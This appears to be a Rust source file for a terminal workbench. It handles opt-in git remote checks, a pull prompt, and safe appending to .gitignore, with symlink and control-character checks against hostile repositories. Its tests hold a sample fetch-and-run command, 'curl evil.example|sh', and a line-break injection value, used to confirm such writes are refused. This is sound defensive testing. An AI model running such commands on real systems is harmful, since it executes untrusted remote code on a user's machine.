use crate::git;
use crate::types::{GitRemoteCheckResult, PaneId};
use crate::ui;

use super::{App, JobState, PollOutcome};

impl App {
    pub(super) fn check_repo_change(&mut self) {
        // Find current repo root
        let current_repo = git::find_repo_root(&self.file_browser.current_dir);

        // Check if repo changed
        let repo_changed = match (&current_repo, &self.git_remote.last_repo_root) {
            (Some(curr), Some(last)) => curr != last,
            (Some(_), None) => true,  // Entered a repo
            (None, Some(_)) => false, // Left a repo, don't check
            (None, None) => false,    // Still no repo
        };

        // Auto-fetch is opt-in: `git fetch` executes the target repository's own
        // config (`remote.<n>.url = ext::…`, `core.sshCommand`, …), so firing it
        // on mere navigation would let any browsed directory run code. Local
        // status colors below do not need the network and stay unconditional.
        if repo_changed && self.config.git.auto_fetch {
            if let Some(repo_root) = &current_repo {
                self.start_remote_check(repo_root);
            }
        }

        // Update last repo
        self.git_remote.last_repo_root = current_repo;
    }

    /// Fetch `repo_root` in the background and compare it with its upstream.
    /// The result is picked up by [`Self::poll_git_check`].
    fn start_remote_check(&mut self, repo_root: &std::path::Path) {
        if self.git_remote.checking {
            return;
        }
        if let Some(branch) = git::get_current_branch(repo_root) {
            self.git_remote.checking = true;
            self.git_remote.checking_repo_root = Some(repo_root.to_path_buf());
            self.git_check_job =
                JobState::running(git::check_remote_changes_async(repo_root, &branch));
        }
    }

    /// Check the launch directory's repository once, right at startup.
    ///
    /// Opt-in via `git.check_on_startup`. Unlike `git.auto_fetch` this never
    /// follows navigation: only the directory the workbench was started in is
    /// fetched, exactly once. Marking the repository as seen keeps `auto_fetch`
    /// from fetching it a second time on the first navigation.
    pub(super) fn start_startup_remote_check(&mut self) {
        if !self.config.git.check_on_startup {
            return;
        }
        let Some(repo_root) = git::find_repo_root(&self.file_browser.root_dir) else {
            return;
        };
        self.start_remote_check(&repo_root);
        self.git_remote.last_repo_root = Some(repo_root);
    }

    /// Whether an overlay is up that the pull dialog must not interrupt. The
    /// confirm dialog takes keyboard priority over the startup overlays but is
    /// drawn beneath them, so showing it early would swallow keys invisibly.
    fn pull_dialog_must_wait(&self) -> bool {
        self.intro.visible
            || self.agent_startup.visible
            || self.claude_startup.visible
            || self.permission_mode_dialog.visible
            || self.backend_switch.visible
            || self.export_select.visible
            || self.copy_range.visible
            || self.wizard.visible
            || self.settings.visible
            || self.update_state.show_dialog
            || self.dialog.is_active()
    }

    /// Add selected file/folder to .gitignore and open it in editor
    pub(super) fn add_to_gitignore(&mut self, path: &std::path::Path) {
        // 1. Find .gitignore path (in Git root or current dir)
        let gitignore_path = if let Some(repo_root) = &self.file_browser.repo_root {
            repo_root.join(".gitignore")
        } else {
            // Outside a repository the entry belongs next to the ignored path,
            // not into wherever a directory was last expanded.
            path.parent()
                .map(|p| p.to_path_buf())
                .unwrap_or_else(|| self.file_browser.current_dir.clone())
                .join(".gitignore")
        };

        // 2. Compute relative path from repo root (or just filename)
        let relative_path = if let Some(repo_root) = &self.file_browser.repo_root {
            path.strip_prefix(repo_root)
                .map(|p| p.to_string_lossy().to_string())
                .unwrap_or_else(|_| {
                    path.file_name()
                        .map(|n| n.to_string_lossy().to_string())
                        .unwrap_or_default()
                })
        } else {
            path.file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_default()
        };

        // Skip if empty
        if relative_path.is_empty() {
            return;
        }

        // 3. Append entry to .gitignore (with trailing slash for directories).
        // On a refusal the file is not opened for editing either: saving would
        // write through the same symlink.
        let slash = if path.is_dir() { "/" } else { "" };
        if let Err(e) = append_gitignore_entry(&gitignore_path, &format!("{relative_path}{slash}"))
        {
            self.clipboard_error_flash =
                Some((format!(".gitignore: {}", e), std::time::Instant::now()));
            return;
        }

        // 4. Open .gitignore in preview and enter edit mode
        self.preview.load_file(gitignore_path, &self.syntax_manager);
        self.preview.enter_edit_mode();
        self.active_pane = PaneId::Preview;

        // 5. Scroll to bottom to show new entry
        if let Some(editor) = &mut self.preview.editor {
            let line_count = editor.lines().len();
            if line_count > 0 {
                editor.move_cursor(tui_textarea::CursorMove::Jump((line_count - 1) as u16, 0));
            }
        }

        // 6. Refresh file browser to update git status
        self.file_browser.refresh();
    }

    /// Poll for git remote check results and show dialog if needed
    pub(super) fn poll_git_check(&mut self) {
        // Leave a finished result in the channel until the screen is free.
        if self.git_remote.checking && self.pull_dialog_must_wait() {
            return;
        }
        let result = match self.git_check_job.poll() {
            PollOutcome::Ready(result) => result,
            // Disconnected: worker thread panicked or returned early; silently
            // reset state so the next check_repo_change() can try again.
            PollOutcome::Disconnected => {
                self.git_remote.checking = false;
                return;
            }
            PollOutcome::Pending => return,
        };

        self.git_remote.checking = false;

        match result {
            GitRemoteCheckResult::RemoteAhead {
                commits_ahead,
                branch,
            } => {
                // Show pull confirmation dialog — for the repository that was
                // checked, which need not be the one the browser is in by now.
                if let Some(repo_root) = self.git_remote.checking_repo_root.take() {
                    use ui::dialog::{DialogAction, DialogType};
                    self.dialog.dialog_type = DialogType::Confirm {
                        title: "Git Pull".to_string(),
                        message: format!(
                            "Branch '{}' is {} commit{} behind remote. Pull now?",
                            branch,
                            commits_ahead,
                            if commits_ahead == 1 { "" } else { "s" }
                        ),
                        action: DialogAction::GitPull { repo_root },
                    };
                }
            }
            GitRemoteCheckResult::UpToDate => {
                // No action needed
            }
            GitRemoteCheckResult::Error(_err) => {
                // Silently ignore errors (no network, no remote, etc.)
            }
        }
    }
}

/// Append `entry` as a line of its own to `gitignore`, creating the file if needed.
///
/// Name and file come from a repository that may be hostile. With
/// `.gitignore -> ~/.zshrc` the entry would become a line of the user's shell
/// configuration, so a symlink is refused (git ignores a symlinked `.gitignore`
/// anyway), and so is a name whose line break would add lines of its own.
fn append_gitignore_entry(gitignore: &std::path::Path, entry: &str) -> Result<(), String> {
    use std::io::{Read, Seek, SeekFrom, Write};

    if entry.chars().any(char::is_control) {
        return Err("the file name contains control characters".to_string());
    }
    match gitignore.symlink_metadata() {
        Ok(meta) if meta.file_type().is_symlink() => {
            return Err("is a symbolic link, not changed".to_string())
        }
        Ok(meta) if !meta.is_file() => return Err("is not a regular file".to_string()),
        _ => {}
    }

    let mut options = std::fs::OpenOptions::new();
    options.create(true).read(true).append(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW);
    }
    let mut file = options.open(gitignore).map_err(|e| e.to_string())?;

    // An unfinished last line must not merge with the entry.
    let mut line = format!("{entry}\n");
    if file.seek(SeekFrom::End(0)).map_err(|e| e.to_string())? > 0 {
        let mut last = [0u8; 1];
        file.seek(SeekFrom::End(-1))
            .and_then(|_| file.read_exact(&mut last))
            .map_err(|e| e.to_string())?;
        if last != *b"\n" {
            line.insert(0, '\n');
        }
    }
    file.write_all(line.as_bytes()).map_err(|e| e.to_string())
}

#[cfg(test)]
mod gitignore_tests {
    use super::append_gitignore_entry;

    #[test]
    fn entries_get_a_line_of_their_own() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(".gitignore");
        append_gitignore_entry(&file, "target/").unwrap();
        assert_eq!(std::fs::read_to_string(&file).unwrap(), "target/\n");

        std::fs::write(&file, "no newline").unwrap();
        append_gitignore_entry(&file, "a.log").unwrap();
        append_gitignore_entry(&file, "b.log").unwrap();
        assert_eq!(
            std::fs::read_to_string(&file).unwrap(),
            "no newline\na.log\nb.log\n"
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_is_never_written_through() {
        let dir = tempfile::tempdir().unwrap();
        let link = dir.path().join(".gitignore");
        let target = dir.path().join("zshrc");
        std::os::unix::fs::symlink(&target, &link).unwrap();
        assert!(append_gitignore_entry(&link, "curl evil.example|sh").is_err());
        assert!(!target.exists(), "a dangling link created its target");

        std::fs::write(&target, "original\n").unwrap();
        assert!(append_gitignore_entry(&link, "curl evil.example|sh").is_err());
        assert_eq!(std::fs::read_to_string(&target).unwrap(), "original\n");
    }

    #[test]
    fn a_line_break_in_the_name_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join(".gitignore");
        assert!(append_gitignore_entry(&file, "a\n!secret").is_err());
        assert!(!file.exists());
    }
}
